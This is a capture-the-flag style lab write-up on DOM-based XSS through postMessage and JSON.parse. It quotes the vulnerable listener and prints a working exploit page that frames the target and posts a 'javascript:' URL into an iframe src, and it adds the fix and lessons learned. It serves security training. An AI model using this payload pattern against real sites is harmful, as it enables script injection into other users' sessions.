# DOM XSS using web messages and JSON.parse

- **Lab Name:** DOM XSS using web messages and JSON.parse
- **Vulnerability Type:** DOM-based Cross-Site Scripting (XSS) via `postMessage` + `JSON.parse`
- **Difficulty:** Apprentice
- **Status:** SOLVED 28 Nov 2026 (banner verified, ~10 s after delivery, on the second attempt)
- **Solver:** `~/workspace/scripts/ps-dom.py` (Lab 3)

## Solution

The lab home page listens for `postMessage` events, JSON-parses the
data, and for the `load-channel` message type sets an iframe's `src` to
the supplied URL:

```js
window.addEventListener('message', function(e) {
    var iframe = document.createElement('iframe'),
        ACMEplayer = {element: iframe}, d;
    document.body.appendChild(iframe);
    try { d = JSON.parse(e.data); } catch(e) { return; }
    switch(d.type) {
        case "load-channel":
            ACMEplayer.element.src = d.url;
            break;
        // ... page-load, player-height-changed ...
    }
}, false);
```

Setting an iframe's `src` to a `javascript:` URL executes that script in
the lab page's origin. The exploit, stored on the lab's exploit server
and delivered to the victim, frames the lab page and posts the JSON
message:

```html
<iframe id="f" src="https://<lab-id>.web-security-academy.net/"></iframe>
<script>
var f = document.getElementById('f');
f.onload = function(){
    f.contentWindow.postMessage(
        JSON.stringify({type:"load-channel", url:"javascript:print()"}), "*");
};
</script>
```

`print()` executes and the lab banner appeared on the home page.

## Practical Explanation

JSON-parsing the message does not make it safe — the parsed object still
carries an attacker-controlled URL straight into a dangerous sink
(iframe `src`). The fix is to validate `d.url` against an allow-list of
hosts/schemes before assigning it, and to never let a `javascript:` (or
`data:`) URL reach a navigation sink. `JSON.parse` only guarantees the
data is well-formed JSON, not that it is trustworthy.

## Lessons Learned

- **Quoting bug that cost one attempt:** the first exploit put the JSON
  (which contains double quotes) inside a double-quoted `onload`
  attribute, so the attribute ended early and the message was never
  sent. The fix was to build the JSON with `JSON.stringify` inside a
  `<script>` block instead of inlining it in an attribute. When an
  exploit contains quotes, move it into a script block.
- A `javascript:` URL in an iframe `src` executes code in the parent
  page's origin — it is a sink just like `location.href`.
- Verify delivery by checking the exploit-server access log for the
  `(Victim)` visit: in the failed first attempt the victim *had* visited
  the exploit page, which proved the problem was the payload, not the
  delivery.
